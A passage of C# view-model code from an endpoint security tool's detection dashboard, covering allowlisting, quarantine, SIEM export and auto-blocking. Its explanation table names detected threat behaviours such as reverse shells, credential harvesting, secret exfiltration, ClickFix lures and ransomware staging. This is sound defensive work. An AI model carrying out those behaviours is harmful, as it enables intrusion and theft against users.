            if ((evRow.HighConfidence || evRow.IsAdvisory) && MatchesAppOrEntity(evRow.AppFamily, evRow.EntityId))
            {
                if (ReferenceEquals(SelectedScoredEvent, evRow))
                {
                    SelectedScoredEvent = null;
                }

                RecentScoredEvents.RemoveAt(i);
            }
        }

        // 4. Remove/reset matching TrackedEntities rows so Tab 3 drops stale ALERT pills.
        for (var i = TrackedEntities.Count - 1; i >= 0; i--)
        {
            var entRow = TrackedEntities[i];
            if (MatchesAppOrEntity(entRow.AppFamily, entRow.EntityId))
            {
                if (ReferenceEquals(SelectedTrackedEntity, entRow))
                {
                    SelectedTrackedEntity = null;
                }

                _trackedEntityMap.Remove(entRow.EntityId);
                TrackedEntities.RemoveAt(i);
            }
        }

        if (!string.IsNullOrWhiteSpace(entityIdClean))
        {
            _trackedEntityMap.Remove(entityIdClean);
        }

        SyncAllowlist();
        RebuildFilteredFindings();
        OnPropertyChanged(nameof(HasRecentScoredEvents));
        OnPropertyChanged(nameof(HasNoRecentScoredEvents));
        OnPropertyChanged(nameof(ScoredEventsTabLabel));
        OnPropertyChanged(nameof(HasTrackedEntities));
        OnPropertyChanged(nameof(HasNoTrackedEntities));
        OnPropertyChanged(nameof(TrackedEntitiesTabLabel));
        TrackedEntitiesText = $"{Math.Max(_lastHealthTrackedEntities, TrackedEntities.Count):N0} / 4,096";
        ActionStatus = $"Marked '{normalizedFamily}' benign — removed {removedCount} detection(s) and added to Local Benign Allowlist (reversible below).";
        HasActionStatus = true;
    }

    [RelayCommand]
    private void RemoveAllowlistedApp(string? app)
    {
        if (string.IsNullOrWhiteSpace(app)) return;
        _client.RemoveAllowlistEntry(app);
        SyncAllowlist();
        ActionStatus = $"Removed '{app}' from local LockTier Neural allowlist.";
        HasActionStatus = true;
    }

    [RelayCommand]
    private void ClearFindings()
    {
        if (IsScoredEventsTab)
        {
            RecentScoredEvents.Clear();
            SelectedScoredEvent = null;
            OnPropertyChanged(nameof(HasRecentScoredEvents));
            OnPropertyChanged(nameof(HasNoRecentScoredEvents));
            OnPropertyChanged(nameof(ScoredEventsTabLabel));
            ActionStatus = "Cleared recent scored events view (in-memory only).";
            HasActionStatus = true;
            return;
        }

        if (IsTrackedEntitiesTab)
        {
            _trackedEntityMap.Clear();
            TrackedEntities.Clear();
            SelectedTrackedEntity = null;
            OnPropertyChanged(nameof(HasTrackedEntities));
            OnPropertyChanged(nameof(HasNoTrackedEntities));
            OnPropertyChanged(nameof(TrackedEntitiesTabLabel));
            ActionStatus = "Cleared tracked entities session view.";
            HasActionStatus = true;
            return;
        }

        Findings.Clear();
        RebuildFilteredFindings();
        ActionStatus = "Cleared LockTier Neural session findings list.";
        HasActionStatus = true;
    }

    /// <summary>
    /// Toast and alert-history click target for a Neural detection. The finding may have been
    /// cleared, marked benign, or trimmed out of the 100-row session list while the toast was open;
    /// never select a row that is no longer present in the list.
    /// </summary>
    internal void OpenFindingFromAlert(NeuralFindingRow? row)
    {
        if (_disposed || row is null)
        {
            return;
        }

        var target = Findings.Contains(row)
            ? row
            : Findings.FirstOrDefault(f =>
                string.Equals(f.EntityId, row.EntityId, StringComparison.OrdinalIgnoreCase) &&
                f.TimestampUtc == row.TimestampUtc);
        if (target is null)
        {
            ActionStatus = "That detection is no longer in the current session list.";
            HasActionStatus = true;
            return;
        }

        ActiveActivityTab = "Detections";

        if (!FilteredFindings.Contains(target))
        {
            if (!string.Equals(SelectedFilter, "All", StringComparison.Ordinal))
            {
                SelectedFilter = "All";
            }

            if (!string.Equals(SelectedSpecialistFilter, "All", StringComparison.Ordinal))
            {
                SelectedSpecialistFilter = "All";
            }

            if (!string.IsNullOrEmpty(SearchQuery))
            {
                SearchQuery = string.Empty;
            }
        }

        if (FilteredFindings.Contains(target))
        {
            SelectedFinding = target;
        }
    }

    [RelayCommand]
    private async Task CopyFindingSummaryAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null) return;
        var pathSegment = row.HasAppPath ? $" | Exe: {row.ProcessContextText}" : string.Empty;
        var summary = $"[{row.DateTimeLabel}] {row.SeverityLabel} ({row.ScoreText}) | {row.AppFamily}{pathSegment} | {row.Family} | {row.ConceptsSummary} | {row.Detail}";
        await _ui.CopyTextAsync(summary, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied summary to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyFindingJsonAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null) return;
        var json = JsonSerializer.Serialize(new
        {
            timestamp = row.DateTimeLabel,
            severity = row.SeverityLabel,
            risk_score = Math.Round(row.RiskScore, 4),
            app_family = row.AppFamily,
            app_path = row.HasAppPath ? row.AppPath : null,
            app_folder = row.HasAppPath || row.HasFilePath ? row.FolderPath : null,
            pid = row.ProcessId,
            threat_family = row.Family,
            signals = row.Concepts,
            explanation = BuildPlainExplanation(row),
            file_path = row.FilePath ?? row.AppPath,
            detail = row.Detail,
            model_version = _activeModelVersion,
        }, IndentedJson);
        await _ui.CopyTextAsync(json, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied finding JSON to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyScoredEventSummaryAsync(NeuralScoredEventRow? rowParam)
    {
        var row = rowParam ?? SelectedScoredEvent;
        if (row is null) return;
        var summary = $"[{row.DateTimeLabel}] {row.VerdictLabel} ({row.ScoreText}, {row.LatencyText}) | {row.SurfaceLabel} | {row.AppFamily} | {row.Detail}";
        await _ui.CopyTextAsync(summary, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied scored event summary to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyScoredEventJsonAsync(NeuralScoredEventRow? rowParam)
    {
        var row = rowParam ?? SelectedScoredEvent;
        if (row is null) return;
        var json = JsonSerializer.Serialize(new
        {
            timestamp = row.DateTimeLabel,
            verdict = row.VerdictLabel,
            surface = row.SurfaceLabel,
            app_family = row.AppFamily,
            entity_id = row.EntityId,
            risk_score = Math.Round(row.RiskScore, 4),
            latency_ms = Math.Round(row.LatencyMs, 2),
            detail = row.Detail,
            model_version = _activeModelVersion,
        }, IndentedJson);
        await _ui.CopyTextAsync(json, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied scored event JSON to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task AllowlistScoredEventAsync(NeuralScoredEventRow? rowParam)
    {
        var row = rowParam ?? SelectedScoredEvent;
        if (row is null || string.IsNullOrWhiteSpace(row.AppFamily)) return;
        await MarkAppBenignAndCleanUiAsync(row.AppFamily, row.EntityId).ConfigureAwait(true);
    }

    [RelayCommand]
    private async Task CopyTrackedEntitySummaryAsync(NeuralTrackedEntityRow? rowParam)
    {
        var row = rowParam ?? SelectedTrackedEntity;
        if (row is null) return;
        var folderSegment = row.HasAppPath ? $" | Folder: {row.FolderPath}" : string.Empty;
        var summary = $"[{row.LastSeenDateTimeLabel}] {row.StatusLabel} (Max {row.MaxScoreText}) | {row.AppFamily}{folderSegment} | {row.EventsCountText} | Last surface: {row.LastSurfaceLabel}";
        await _ui.CopyTextAsync(summary, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied entity summary to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task CopyTrackedEntityJsonAsync(NeuralTrackedEntityRow? rowParam)
    {
        var row = rowParam ?? SelectedTrackedEntity;
        if (row is null) return;
        var json = JsonSerializer.Serialize(new
        {
            entity_id = row.EntityId,
            app_family = row.AppFamily,
            app_folder = row.HasAppPath ? row.FolderPath : null,
            app_path = row.HasAppPath ? row.AppPath : null,
            status = row.StatusLabel,
            events_scored = row.EventsCount,
            max_risk_score = Math.Round(row.MaxRiskScore, 4),
            last_surface = row.LastSurfaceLabel,
            last_seen = row.LastSeenDateTimeLabel,
            model_version = _activeModelVersion,
        }, IndentedJson);
        await _ui.CopyTextAsync(json, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied entity JSON to clipboard.";
        HasCopyStatus = true;
    }

    [RelayCommand]
    private async Task QuarantineSelectedFileAsync(NeuralFindingRow? rowParam)
    {
        var row = rowParam ?? SelectedFinding;
        if (row is null || string.IsNullOrWhiteSpace(row.FilePath))
        {
            ActionStatus = "This behavioral detection does not reference a local file path to quarantine.";
            HasActionStatus = true;
            return;
        }

        if (LocalQuarantineStore.IsProtectedSystemPath(row.FilePath))
        {
            ActionStatus = "Refused: OS system directories and LockTier binaries can never be quarantined.";
            HasActionStatus = true;
            return;
        }

        if (!File.Exists(row.FilePath))
        {
            ActionStatus = $"File no longer exists on disk: {row.FilePath}";
            HasActionStatus = true;
            return;
        }

        var confirmed = await _ui.ConfirmAsync(
            "Confirm Safe Quarantine",
            $"Move this file into LockTier's Safe Quarantine Vault (.quar, non-executable)?\n\n" +
            $"File: {row.FilePath}\n" +
            $"Neural detection: {row.Family} ({row.ScoreText})\n\n" +
            "Nothing is deleted — you can restore & trust it anytime from Guard Dashboard → Safe Quarantine Vault.",
            "Quarantine File",
            destructive: true,
            CancellationToken.None).ConfigureAwait(true);
        if (!confirmed) return;

        var result = _quarantine.QuarantineFile(
            row.FilePath,
            $"LockTier Neural ({row.Family}, {row.ScoreText}) — user-confirmed quarantine");
        ActionStatus = result.Message;
        HasActionStatus = true;
    }

    [RelayCommand]
    private async Task CopyFindingOcsfAsync()
    {
        var row = SelectedFinding;
        if (row is null) return;
        var (ocsfJson, _) = FormatSiemPayload(row, _activeModelVersion, SiemFormat, _enterpriseOcsfFormatter);
        if (string.IsNullOrWhiteSpace(ocsfJson)) return;
        await _ui.CopyTextAsync(ocsfJson, CancellationToken.None).ConfigureAwait(true);
        CopyStatusText = "Copied secret-free OCSF Detection Finding JSON to clipboard.";
        HasCopyStatus = true;
    }

    internal static (string Payload, string ContentType) FormatSiemPayload(
        NeuralFindingRow row,
        string modelVersion,
        string? siemFormat,
        Func<NeuralFindingRow, string, string>? ocsfFormatter)
    {
        var normalizedFormat = NormalizeSiemFormat(siemFormat);
        if (normalizedFormat == NeuralSiemFormat.Cef)
        {
            var severity = (int)Math.Clamp(Math.Round(row.RiskScore * 10.0), 1, 10);
            var cef = CefSiemFormatter.FormatDetection(
                signatureId: $"LT-NEURAL-{row.Family.ToUpperInvariant()}",
                name: $"LockTier Neural {row.Family}",
                severity: severity,
                action: row.WasBlocked ? "blocked" : "observed",
                category: row.Surface,
                appName: row.AppFamily,
                detail: $"{row.ConceptsSummary} | {row.Detail}",
                timestampUtc: row.TimestampUtc);
            return (cef, "text/plain");
        }

        if (ocsfFormatter is not null)
        {
            return (ocsfFormatter(row, modelVersion), "application/json");
        }

        var ocsf = OcsfSiemFormatter.FormatDetection(
            signatureId: $"LT-NEURAL-{row.Family.ToUpperInvariant()}",
            name: $"LockTier Neural {row.Family}",
            severity: (int)Math.Clamp(Math.Round(row.RiskScore * 10.0), 1, 10),
            action: row.WasBlocked ? "blocked" : "observed",
            category: row.Family,
            appName: row.AppFamily,
            detail: $"{row.ConceptsSummary} | {row.Detail}",
            timestampUtc: row.TimestampUtc,
            schemaVersion: OcsfSiemFormatter.ResolveSchemaVersion(normalizedFormat),
            modelVersion: modelVersion);
        return (ocsf, "application/json");
    }

    private void TryEmitOcsfToSiemWebhook(NeuralFindingRow row)
    {
        var format = NormalizeSiemFormat(SiemFormat);
        var formatter = _enterpriseOcsfFormatter;
        if (format == NeuralSiemFormat.Cef)
        {
            return;
        }

        var modelVersion = _activeModelVersion;
        _ = Task.Run(async () =>
        {
            try
            {
                if (StrictOfflineGate.IsActive() || LockTierGuardModeStore.IsStrictOfflineActive())
                {
                    return;
                }

                var license = LockTier.Core.LockTierLicenseVerifier.LoadFromMachineOrEnvironment();
                var siemUri = EnterpriseAdminConfigStore.TryResolveSiemWebhookUri(license);
                if (siemUri is null || !EnterpriseAdminConfigStore.IsSafeSiemWebhookUri(siemUri, allowLoopbackHttp: true))
                {
                    return;
                }

                var (payload, contentType) = FormatSiemPayload(row, modelVersion, format, formatter);
                if (string.IsNullOrWhiteSpace(payload))
                {
                    return;
                }

                using var req = new System.Net.Http.HttpRequestMessage(System.Net.Http.HttpMethod.Post, siemUri);
                req.Content = new System.Net.Http.StringContent(payload, System.Text.Encoding.UTF8, contentType);
                using var resp = await SiemWebhookHttp.SendAsync(req).ConfigureAwait(false);
            }
            catch
            {
                // Best-effort non-blocking SIEM delivery; never stall local detection UI.
            }
        });
    }

    private async Task StartNeuralAsync()
    {
        try
        {
            StatusBadge = "STARTING";
            var (started, message) = await _client.StartAsync().ConfigureAwait(true);
            if (!NeuralEnabled || _disposed)
            {
                _client.Stop();
                StatusBadge = "OFF";
                LatencyP50Text = "—";
                RaiseModeProperties();
                return;
            }

            if (!started)
            {
                StatusBadge = "UNAVAILABLE";
                ActionStatus = message;
                HasActionStatus = true;
                LatencyP50Text = "—";
                StatusText = message;
                if (IsPermanentUnavailableMessage(message))
                {
                    _sidecarUnavailableForSession = true;
                }

                RaiseModeProperties();
                return;
            }

            _consecutiveCrashRestarts = 0;
            _sidecarUnavailableForSession = false;
            StatusBadge = $"RUNNING · v{_activeModelVersion}";
            ActionStatus = message;
            HasActionStatus = false;
            await RefreshHealthAsync().ConfigureAwait(true);
        }
        catch (Exception ex)
        {
            StatusBadge = "UNAVAILABLE";
            ActionStatus = $"Could not start LockTier Neural: {ex.Message}";
            HasActionStatus = true;
            LatencyP50Text = "—";
            RaiseModeProperties();
        }
    }

    private async Task CheckAndAutoSyncModelAsync(bool hasValidLocalBundle, bool autoDownload = true)
    {
        try
        {
            var currentVer = hasValidLocalBundle ? _activeModelVersion : string.Empty;
            var (updateAvailable, latestVersion, baseUrl) = await _client.CheckForModelUpdateAsync(currentVer).ConfigureAwait(true);
            if (!updateAvailable || string.IsNullOrWhiteSpace(baseUrl) || _disposed)
            {
                if (!_disposed)
                {
                    ClearModelUpdateNotice();
                }

                return;
            }

            if (!string.IsNullOrWhiteSpace(latestVersion))
            {
                SetModelUpdateNotice(latestVersion);
            }

            if (!autoDownload)
            {
                return;
            }

            var (ok, message, _) = await _client.DownloadSignedBundleAsync(baseUrlOverride: baseUrl).ConfigureAwait(true);
            if (ok && !_disposed)
            {
                _sidecarUnavailableForSession = false;
                if (!string.IsNullOrWhiteSpace(latestVersion))
                {
                    _activeModelVersion = latestVersion;
                }

                ClearModelUpdateNotice();
                ModelBundleSummaryText = message;
                ActionStatus = $"Auto-synced signed LockTier Neural v{_activeModelVersion}.";
                HasActionStatus = true;
                if (NeuralEnabled)
                {
                    _client.Stop();
                    await StartNeuralAsync().ConfigureAwait(true);
                }
            }
        }
        catch
        {
        }
    }

    private void SaveSettings()
    {
        if (!_settingsStore.TryLoadRaw(out var current))
        {
            if (File.Exists(_settingsStore.SettingsPath))
            {
                return;
            }

            current = new NeuralGuardSettings();
        }

        _settingsStore.Save(current with
        {
            Enabled = NeuralEnabled,
            StartWithWindows = StartWithWindows,
            AutoSyncModel = AutoSyncModel,
            EdgeJudgeEnabled = EdgeJudgeEnabled,
            CommunitySharingEnabled = SharingEnabled,
            TextAgentEnabled = TextAgentEnabled,
            EndpointNetEnabled = EndpointNetEnabled,
            AutoBlockUntrustedHighConf = AutoBlockUntrustedHighConf,
            SiemFormat = NormalizeSiemFormat(SiemFormat),
        });
    }

    private void SyncAllowlist()
    {
        AllowlistedApps.Clear();
        foreach (var app in _client.GetAllowlistedApps())
        {
            AllowlistedApps.Add(app);
        }

        OnPropertyChanged(nameof(HasAllowlistedApps));
    }

    private void RebuildFilteredFindings()
    {
        HighConfCount = Findings.Count(f => f.HighConfidence);
        AdvisoryCount = Findings.Count(f => !f.HighConfidence);

        var q = (SearchQuery ?? string.Empty).Trim();
        var desired = Findings.Where(f =>
            (SelectedFilter switch
            {
                "High-Conf" => f.HighConfidence,
                "Advisory" => !f.HighConfidence,
                _ => true,
            }) &&
            (SelectedSpecialistFilter switch
            {
                "AI Agent & Text" => string.Equals(f.SpecialistTag, "text_agent", StringComparison.Ordinal),
                "Endpoint & Network" => string.Equals(f.SpecialistTag, "endpoint_net", StringComparison.Ordinal),
                _ => true,
            }) &&
            (q.Length == 0 ||
             f.AppFamily.Contains(q, StringComparison.OrdinalIgnoreCase) ||
             f.Family.Contains(q, StringComparison.OrdinalIgnoreCase) ||
             f.ConceptsSummary.Contains(q, StringComparison.OrdinalIgnoreCase) ||
             f.Detail.Contains(q, StringComparison.OrdinalIgnoreCase))).ToList();

        var prev = SelectedFinding;
        FilteredFindings.Clear();
        foreach (var item in desired)
        {
            FilteredFindings.Add(item);
        }

        SelectedFinding = prev is not null && FilteredFindings.Contains(prev)
            ? prev
            : FilteredFindings.FirstOrDefault();

        OnPropertyChanged(nameof(HasFindings));
        OnPropertyChanged(nameof(HasNoFindings));
        OnPropertyChanged(nameof(EmptyFindingsMessage));
        OnPropertyChanged(nameof(DetectionsTabLabel));
        OnPropertyChanged(nameof(CompactMetricsText));
    }

    private void RaiseModeProperties()
    {
        OnPropertyChanged(nameof(IsNeuralOn));
        OnPropertyChanged(nameof(IsNeuralOff));
        OnPropertyChanged(nameof(IsRunning));
        OnPropertyChanged(nameof(SimpleStatusBadge));
        OnPropertyChanged(nameof(MiniButtonText));
        OnPropertyChanged(nameof(CompactMetricsText));
        OnPropertyChanged(nameof(EnginePairText));
        OnPropertyChanged(nameof(IsMdmEnforced));
        OnPropertyChanged(nameof(CanMarkBenign));
        OnPropertyChanged(nameof(MarkBenignToolTip));
        OnPropertyChanged(nameof(MdmStatusText));
        RaiseSharingProperties();
    }

    private void RaiseSharingProperties()
    {
        OnPropertyChanged(nameof(IsSharingOn));
        OnPropertyChanged(nameof(IsSharingOff));
        OnPropertyChanged(nameof(SharingBadgeText));
        OnPropertyChanged(nameof(SharingDetailText));
    }

    internal static IReadOnlyList<string> FilterFactualConcepts(NormalizedBehaviorEvent ev, IReadOnlyList<string>? concepts)
    {
        if (concepts is null || concepts.Count == 0)
        {
            return Array.Empty<string>();
        }

        if (ev.IsTempOrDownloads)
        {
            return concepts;
        }

        List<string>? filtered = null;
        for (var i = 0; i < concepts.Count; i++)
        {
            var c = concepts[i];
            var normalized = (c ?? string.Empty).Trim().ToLowerInvariant();
            if (normalized is "staging_drop" or "temp_staging")
            {
                if (filtered is null)
                {
                    filtered = new List<string>(concepts.Count - 1);
                    for (var j = 0; j < i; j++)
                    {
                        filtered.Add(concepts[j]);
                    }
                }

                continue;
            }

            if (c is not null)
            {
                filtered?.Add(c);
            }
        }

        return filtered ?? concepts;
    }

    internal NeuralFindingRow BuildFindingRow(NormalizedBehaviorEvent ev, NeuralScoreResult score, bool? wasBlockedOverride = null)
    {
        var factualConcepts = FilterFactualConcepts(ev, score.Concepts);
        var conceptsText = factualConcepts.Count > 0 ? string.Join(", ", factualConcepts) : "behavioral_sequence";
        var isSignedNetworkFlow = ev.IsSignedBinary &&
            string.Equals(ev.Surface, "network_flow", StringComparison.OrdinalIgnoreCase);
        var extractedPath = isSignedNetworkFlow ? null : TryExtractSafeQuarantinePath(ev.Text);
        var entityAppPath = _entityAppPaths is not null && _entityAppPaths.TryGetValue(ev.EntityId, out var knownAppPath)
            ? knownAppPath
            : null;
        ObservedProcessIdentity? identity = TryResolveObservedProcessIdentity(ev.EntityId);
        var entityPid = identity?.ProcessId;
        var entityStartTimeUtc = identity?.StartTimeUtc;
        var recordedProcessName = identity?.NormalizedProcessName;
        if (!isSignedNetworkFlow &&
            extractedPath is null &&
            !string.IsNullOrWhiteSpace(entityAppPath) &&
            !LocalQuarantineStore.IsProtectedSystemPath(entityAppPath) &&
            File.Exists(entityAppPath))
        {
            extractedPath = entityAppPath;
        }

        // Only mark BLOCKED when the caller/enforcement layer actually blocked the action.
        var wasBlocked = wasBlockedOverride ?? ev.ActionWasBlocked;

        return new NeuralFindingRow(
            DateTimeOffset.UtcNow,
            ev.EntityId,
            ev.AppFamily,
            score.Family,
            score.RiskScore,
            score.HighConfidence,
            factualConcepts,
            conceptsText,
            NeuralBehaviorFeatureExtractor.RedactText(ev.Text, 180),
            extractedPath,
            score.EdgeVerified,
            score.EdgeJudgeVersion,
            entityAppPath,
            entityPid,
            ev.Surface,
            wasBlocked,
            entityStartTimeUtc,
            recordedProcessName);
    }

    internal static bool ShouldAutoBlockUntrustedFinding(
        bool autoBlockEnabled,
        NormalizedBehaviorEvent ev,
        NeuralScoreResult score,
        NeuralFindingRow row) =>
        autoBlockEnabled &&
        score.HighConfidence &&
        score.RiskScore >= 0.92f &&
        ev.IsTempOrDownloads &&
        !ev.IsLolbin &&
        !ev.IsSignedBinary &&
        !ev.IsSystemDir &&
        row.CanBlockOutbound &&
        !string.IsNullOrWhiteSpace(row.AppPath);

    private void OnFindingRaised(NormalizedBehaviorEvent ev, NeuralScoreResult score)
    {
        // Synthetic self-test probes are rendered directly by TestNeuralAsync and must never
        // duplicate rows, emit production SIEM/OCSF webhooks, or fire critical red toasts.
        if (ev.EntityId.StartsWith("neural-self-test-", StringComparison.OrdinalIgnoreCase))
        {
            return;
        }

        var row = BuildFindingRow(ev, score);
        var conceptsText = row.ConceptsSummary;

        Dispatcher.UIThread.Post(() =>
        {
            if (_disposed) return;

            var nowUtc = DateTimeOffset.UtcNow;
            var dedupeKey = $"{ev.EntityId}|{score.Family}|{row.Detail}";
            if (_recentFindingDedupe.TryGetValue(dedupeKey, out var suppressedUntil) && suppressedUntil > nowUtc)
            {
                return;
            }

            if (_recentFindingDedupe.Count > 256)
            {
                foreach (var stale in _recentFindingDedupe.Where(kv => kv.Value <= nowUtc).Select(kv => kv.Key).ToList())
                {
                    _recentFindingDedupe.Remove(stale);
                }
            }

            _recentFindingDedupe[dedupeKey] = nowUtc.AddSeconds(60);

            Findings.Insert(0, row);
            while (Findings.Count > 100)
            {
                Findings.RemoveAt(Findings.Count - 1);
            }

            RebuildFilteredFindings();
            if (score.HighConfidence)
            {
                TryEmitOcsfToSiemWebhook(row);

                // Opt-in Auto-Block Untrusted (High-Conf >= 92%): strictly unsigned non-system staging binaries, never LOLBins
                if (ShouldAutoBlockUntrustedFinding(AutoBlockUntrustedHighConf, ev, score, row) &&
                    _blockOutboundApp is not null &&
                    TryConsumeAutoBlockCooldown(row.AppPath!, nowUtc))
                {
                    var targetAppPath = row.AppPath!;
                    _ = Task.Run(async () =>
                    {
                        try
                        {
                            var blocked = await _blockOutboundApp(targetAppPath).ConfigureAwait(false);
                            if (blocked && !_disposed)
                            {
                                Dispatcher.UIThread.Post(() =>
                                {
                                    if (_disposed) return;
                                    var updated = row with { WasBlocked = true };
                                    var idx = Findings.IndexOf(row);
                                    if (idx >= 0)
                                    {
                                        Findings[idx] = updated;
                                        if (ReferenceEquals(SelectedFinding, row))
                                        {
                                            SelectedFinding = updated;
                                        }

                                        RebuildFilteredFindings();
                                    }

                                    TryEmitOcsfToSiemWebhook(updated);
                                    var blockedPct = Math.Round(score.RiskScore * 100.0);
                                    LockTierAlertService.Show(
                                        $"Neural AI blocked ({blockedPct:0}% · {score.Family})",
                                        $"{ev.AppFamily}: outbound traffic auto-blocked ({conceptsText}). Click to inspect or manage firewall rule.",
                                        onOpen: () => OpenFindingFromAlert(updated),
                                        page: typeof(LockTierNeuralDashboardPageViewModel),
                                        critical: true);
                                });
                            }
                        }
                        catch
                        {
                        }
                    });
                }

                // Avoid noisy popups for observe-only signed system process-spawn alerts; keep them visible in Neural AI tab
                var suppressQuietObservePopup = !row.WasBlocked &&
                                                string.Equals(ev.Surface, "process_spawn", StringComparison.OrdinalIgnoreCase) &&
                                                ev.IsSignedBinary &&
                                                ev.IsSystemDir;
                if (!suppressQuietObservePopup)
                {
                    var pct = Math.Round(score.RiskScore * 100.0);
                    LockTierAlertService.Show(
                        $"Neural AI {(row.WasBlocked ? "blocked" : "alert")} ({pct:0}% · {score.Family})",
                        $"{ev.AppFamily}: suspicious behavior ({conceptsText}). Click to inspect, kill/block, or mark benign.",
                        onOpen: () => OpenFindingFromAlert(row),
                        page: typeof(LockTierNeuralDashboardPageViewModel),
                        critical: true);
                }
            }

            else if (score.RiskScore >= 0.55f && score.RiskScore < 0.85f)
            {
                _ = TryScheduleAdvisoryCorroborationAsync(ev, score, row);
            }

            if (nowUtc - _lastFindingHealthRefreshUtc >= TimeSpan.FromSeconds(5))
            {
                _lastFindingHealthRefreshUtc = nowUtc;
                _ = RefreshHealthAsync();
            }
        });
    }

    internal static string? TryExtractSafeQuarantinePath(string? text)
    {
        if (string.IsNullOrWhiteSpace(text)) return null;
        try
        {
            string? fallbackNonScript = null;
            foreach (Match m in LocalFilePathRx.Matches(text))
            {
                if (!m.Success) continue;
                var candidate = m.Groups["path"].Value.Trim().Trim('"', '\'');
                if (string.IsNullOrWhiteSpace(candidate) ||
                    IsScriptInterpreterPath(candidate) ||
                    LocalQuarantineStore.IsProtectedSystemPath(candidate) ||
                    !File.Exists(candidate))
                {
                    continue;
                }

                var normalized = NormalizeScriptAllowlistPath(candidate);
                if (NeuralFindingRow.IsAllowableScriptPath(normalized))
                {
                    return normalized;
                }

                fallbackNonScript ??= normalized;
            }

            return fallbackNonScript;
        }
        catch
        {
            return null;
        }
    }

    internal static string BuildPlainExplanation(NeuralFindingRow row)
    {
        var baseText = row.Family switch
        {
            "clickfix_lure" => "This looks like a hidden shell or fake-CAPTCHA command sequence trying to download and run code silently.",
            "credential_theft" => "An app or script behaved like it was hunting for saved passwords, browser cookies, SSH keys, or cloud credentials.",
            "webshell_aof" => "A server or background service spawned an unusual shell or staging command chain.",
            "mcp_tool_abuse" => "An AI agent tool sequence showed signs of schema tampering, unexpected privilege escalation, or unauthorized file/command access.",
            "prompt_exfil" => "Text or tool traffic resembled a prompt-injection attempt trying to exfiltrate sensitive local data.",
            "c2_beacon_dga" => "Network or DNS patterns resembled command-and-control beaconing or generated domain tunneling.",
            "ransomware_staging" => "Rapid shadow-copy tampering, mass file staging, or encryption-prep behavior was observed.",
            _ => "Unusual multi-step behavior crossed LockTier Neural's local threshold. If you recognize this app and action, click 'Mark Benign (Allowlist)'.",
        };

        var allowStagingClaim = !row.HasAppPath || IsTempOrDownloadsStagingPath(row.AppPath);
        var notes = new List<string>();
        foreach (var concept in row.Concepts)
        {
            var normalizedConcept = concept.Trim().ToLowerInvariant();
            if (!allowStagingClaim && normalizedConcept is "staging_drop" or "temp_staging")
            {
                continue;
            }

            var note = normalizedConcept switch
            {
                "staging_drop" or "temp_staging" => "ran from a temporary/Downloads folder or staged a new file",
                "unfamiliar_egress" => "connected to an unfamiliar external IP or port",
                "dga_or_dns_tunnel" or "c2_beacon" => "used a raw IP, beaconing cadence, or algorithm-like hostname",
                "hidden_shell" or "obfuscated_shell" or "hidden_exec" or "hidden_powershell" => "used obfuscated or hidden shell flags",
                "credential_access" or "credential_harvest" or "credential_target" or "sensitive_path_access" => "touched a password, cookie, or key store",
                "secret_exfiltration" or "prompt_exfil" => "attempted to exfiltrate sensitive tokens or local secrets",
                "lolbin_chain" => "chained built-in OS admin tools (LOLBins)",
                "prompt_injection" or "prompt_injection_cue" => "contained prompt-injection phrasing",
                "mcp_tamper" or "mcp_schema_tamper" or "tool_schema_anomaly" => "modified or tampered with MCP/agent tool schemas or guard config",
                "mcp_privilege_escalation" or "tool_abuse" => "escalated privileges or abused an AI agent tool",
                "clickfix_pipe_or_lure" => "matched a ClickFix copy-paste remote execution lure",
                "crypto_clipper_swap" => "swapped a cryptocurrency address in the clipboard",
                "webshell_chain" or "webshell_server_child" or "reverse_shell" => "spawned a suspicious server-child or reverse-shell command chain",
                "rapid_recon_chain" => "executed a rapid host/network reconnaissance command burst",
                "ransomware_prep" or "ransomware_burst" or "shadow_copy_delete" or "mass_file_staging" => "showed shadow-copy deletion or rapid mass file modification",
                _ => null,
            };
            if (note is not null && !notes.Contains(note))
            {
                notes.Add(note);
            }
        }

        var parts = new List<string> { baseText };
        if (notes.Count > 0)
        {
            parts.Add("Why flagged: " + string.Join("; ", notes) + ".");
        }

        if (row.HasAppPath)
        {
            parts.Add($"Source folder: {row.FolderPath}.");
        }

        return string.Join(" ", parts);
    }

    private static string FormatSurfaceLabel(string? surface) =>
        (surface ?? string.Empty).Trim().ToLowerInvariant() switch
        {
            "network_flow" => "Network",
            "dns_query" => "DNS",
            "clipboard_event" => "Clipboard",
            "mcp_agent_tool" => "AI Agent",
            "gateway_dlp" => "AI Gateway",
            "process_spawn" => "Process",
            _ => "Endpoint",
        };

    private const int MaxPendingScoredEvents = 2048;

    private void OnEventScored(NormalizedBehaviorEvent ev, NeuralScoreResult score)
    {
        if (_disposed || ev is null || score is null)
        {
            return;
        }

        while (_pendingScoredEvents.Count >= MaxPendingScoredEvents && _pendingScoredEvents.TryDequeue(out _))
        {
        }

        _pendingScoredEvents.Enqueue((ev, score, DateTimeOffset.UtcNow));
        if (Interlocked.CompareExchange(ref _scoredFlushScheduled, 1, 0) == 0)
        {
            _ = Task.Delay(150).ContinueWith(
                _ => Dispatcher.UIThread.Post(FlushPendingScoredEvents),
                CancellationToken.None,
                TaskContinuationOptions.None,
                TaskScheduler.Default);
        }
    }

    private void FlushPendingScoredEvents()
    {
        Interlocked.Exchange(ref _scoredFlushScheduled, 0);
        if (_disposed)
        {
            while (_pendingScoredEvents.TryDequeue(out _)) { }
            return;
        }

        var processed = 0;
        var lastLatencyMs = 0f;
        while (processed < 64 && _pendingScoredEvents.TryDequeue(out var item))
        {
            processed++;
            _localEventsScored++;
            var (ev, score, nowUtc) = item;
            if (score.LatencyMs > 0f)
            {
                lastLatencyMs = score.LatencyMs;
            }
            var surfaceLabel = FormatSurfaceLabel(ev.Surface);
